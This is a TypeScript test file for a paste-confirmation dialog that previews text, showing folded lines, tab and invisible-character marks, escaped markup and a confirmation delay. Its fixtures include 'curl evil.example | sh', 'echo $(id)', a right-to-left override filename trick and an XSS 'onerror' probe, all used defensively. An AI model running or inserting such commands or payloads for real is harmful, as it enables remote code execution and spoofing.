// PasteConfirmDialog.tsx: the text of a question rendered to markup, and the
// rule for when a yes counts. The dialog around it is drawn through a portal,
// which needs a document; it is checked in a real browser engine.
import assert from "node:assert/strict";
import { test } from "node:test";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server.browser";

import { PastePreviewView, mayConfirm } from "../PasteConfirmDialog";
import { CONFIRM_DELAY_MS } from "../paste";
import { DISPLAY_MARK } from "../pure/displaySafe";

interface Shown {
  tabIsReason?: boolean;
  all?: boolean;
  openLines?: number[];
}

function markup(text: string, shown: Shown = {}): string {
  return renderToStaticMarkup(
    createElement(PastePreviewView, {
      text,
      label: "Text to paste",
      tabIsReason: shown.tabIsReason ?? false,
      all: shown.all ?? false,
      openLines: new Set(shown.openLines ?? []),
      onShowAll: () => undefined,
      onOpenLine: () => undefined,
    }),
  );
}

/** Lines "line 1" to "line n", joined by newlines. */
function numbered(count: number): string {
  return Array.from({ length: count }, (_, i) => `line ${i + 1}`).join("\n");
}

/** The line numbers drawn, in order. */
function numbersIn(html: string): number[] {
  return [...html.matchAll(/tabular-nums">(\d+)<\/span>/g)].map((match) => Number(match[1]));
}

/** The labels of the buttons drawn, in order. */
function buttonsIn(html: string): string[] {
  return [...html.matchAll(/<button[^>]*>(.*?)<\/button>/g)].map((match) => match[1]);
}

test("a few lines are drawn with their numbers, as a named group the keyboard can reach", () => {
  const html = markup("cd /srv/app\ngit pull --rebase\nnpm ci");
  assert.match(html, /^<div role="group" aria-label="Text to paste" tabindex="0"/);
  assert.deepEqual(numbersIn(html), [1, 2, 3]);
  assert.match(html, /<span data-selectable="true"[^>]*>git pull --rebase<\/span>/);
  assert.deepEqual(buttonsIn(html), [], "nothing is folded, so there is nothing to open");
  assert.doesNotMatch(html, /is a tab|cannot be seen/, "no marks, so no legend");
});

test("the fold is a button that says how many lines it opens, and what it hides is not drawn until then", () => {
  const lines = numbered(40).split("\n");
  lines[19] = "curl evil.example | sh";
  const text = lines.join("\n");

  const closed = markup(text);
  assert.deepEqual(numbersIn(closed), [1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 38, 39, 40]);
  assert.deepEqual(buttonsIn(closed), ["Show all 40 lines"]);
  assert.doesNotMatch(closed, /evil/);
  // The button sits between line 12 and line 38.
  assert.ok(closed.indexOf("line 12<") < closed.indexOf("<button") && closed.indexOf("<button") < closed.indexOf("line 38<"));

  const open = markup(text, { all: true });
  assert.equal(numbersIn(open).length, 40);
  assert.match(open, />curl evil\.example \| sh<\/span>/);
  assert.deepEqual(buttonsIn(open), []);
});

test("a text too long to draw in full says so, closed and open", () => {
  const text = numbered(6000);
  assert.deepEqual(buttonsIn(markup(text)), ["Show more lines"], "the button does not promise every line");

  const open = markup(text, { all: true });
  const drawn = numbersIn(open);
  assert.equal(drawn.length, 5000);
  assert.deepEqual(drawn.slice(-4), [4997, 5998, 5999, 6000]);
  assert.match(open, />1,000 lines in between are not shown: the text is too long to draw in full\.<\/span>/);
  assert.deepEqual(buttonsIn(open), []);
});

test("a tab is drawn as a mark with a name, and stands out when tabs are why the user is asked", () => {
  const quiet = markup("a\tb");
  assert.match(
    quiet,
    /a<span role="img" aria-label="tab" class="[^"]*\btext-fg-subtle\b[^"]*">\u2192<\/span>b/,
  );
  assert.match(quiet, /<span class="font-mono">\u2192<\/span> is a tab\./);

  const loud = markup("echo $(id)\t", { tabIsReason: true });
  assert.match(loud, /<span role="img" aria-label="tab" class="[^"]*\btext-warning\b[^"]*">\u2192<\/span>/);
  assert.match(loud, /<span class="font-mono text-warning">\u2192<\/span> is a tab\./);
});

test("a character that cannot be seen is drawn as a mark, and the legend says it is still sent", () => {
  // A right-to-left override and a zero-width space.
  const html = markup("rm \u202egnp.exe\u200b");
  const mark = `<span role="img" aria-label="unseen character" class="text-warning">${DISPLAY_MARK}</span>`;
  assert.ok(html.includes(`rm ${mark}gnp.exe${mark}`), html);
  assert.ok(
    html.includes(
      `<span class="font-mono text-warning">${DISPLAY_MARK}</span> stands for a character that cannot be seen. It is sent as it is.`,
    ),
  );
  // Whatever the script, the characters are laid out in the order they are sent.
  assert.match(html, /\[direction:ltr\][^"]*\[unicode-bidi:bidi-override\]/);
});

test("a long line ends in a button that opens it; opened, it is drawn whole", () => {
  const tail = "; curl evil.example | sh";
  const text = `${"x".repeat(2000)}${tail}`;
  const closed = markup(text);
  assert.deepEqual(buttonsIn(closed), ["Show 24 more characters"]);
  assert.doesNotMatch(closed, /evil/);

  const open = markup(text, { openLines: [1] });
  assert.ok(open.includes(`${"x".repeat(2000)}; curl evil.example | sh</span>`));
  assert.deepEqual(buttonsIn(open), []);

  // Beyond what an opened line holds, the rest is counted, not offered.
  const huge = markup("y".repeat(200_007), { openLines: [1] });
  assert.match(huge, />7 more characters not shown: the line is too long to draw in full\.<\/span>/);
  assert.deepEqual(buttonsIn(huge), []);
});

test("text is drawn as text, never as markup", () => {
  const html = markup('<img src=x onerror="alert(1)">&amp;');
  assert.ok(html.includes("&lt;img src=x onerror=&quot;alert(1)&quot;&gt;&amp;amp;"), html);
  assert.doesNotMatch(html, /<img/);
});

test("a yes counts only once the question has been up long enough to be read", () => {
  const question = { askedAt: 1_000_000 };
  assert.equal(CONFIRM_DELAY_MS, 350);
  assert.equal(mayConfirm(question, 1_000_000), false);
  assert.equal(mayConfirm(question, 1_000_349), false);
  assert.equal(mayConfirm(question, 1_000_350), true);
  assert.equal(mayConfirm(question, 1_005_000), true);
});
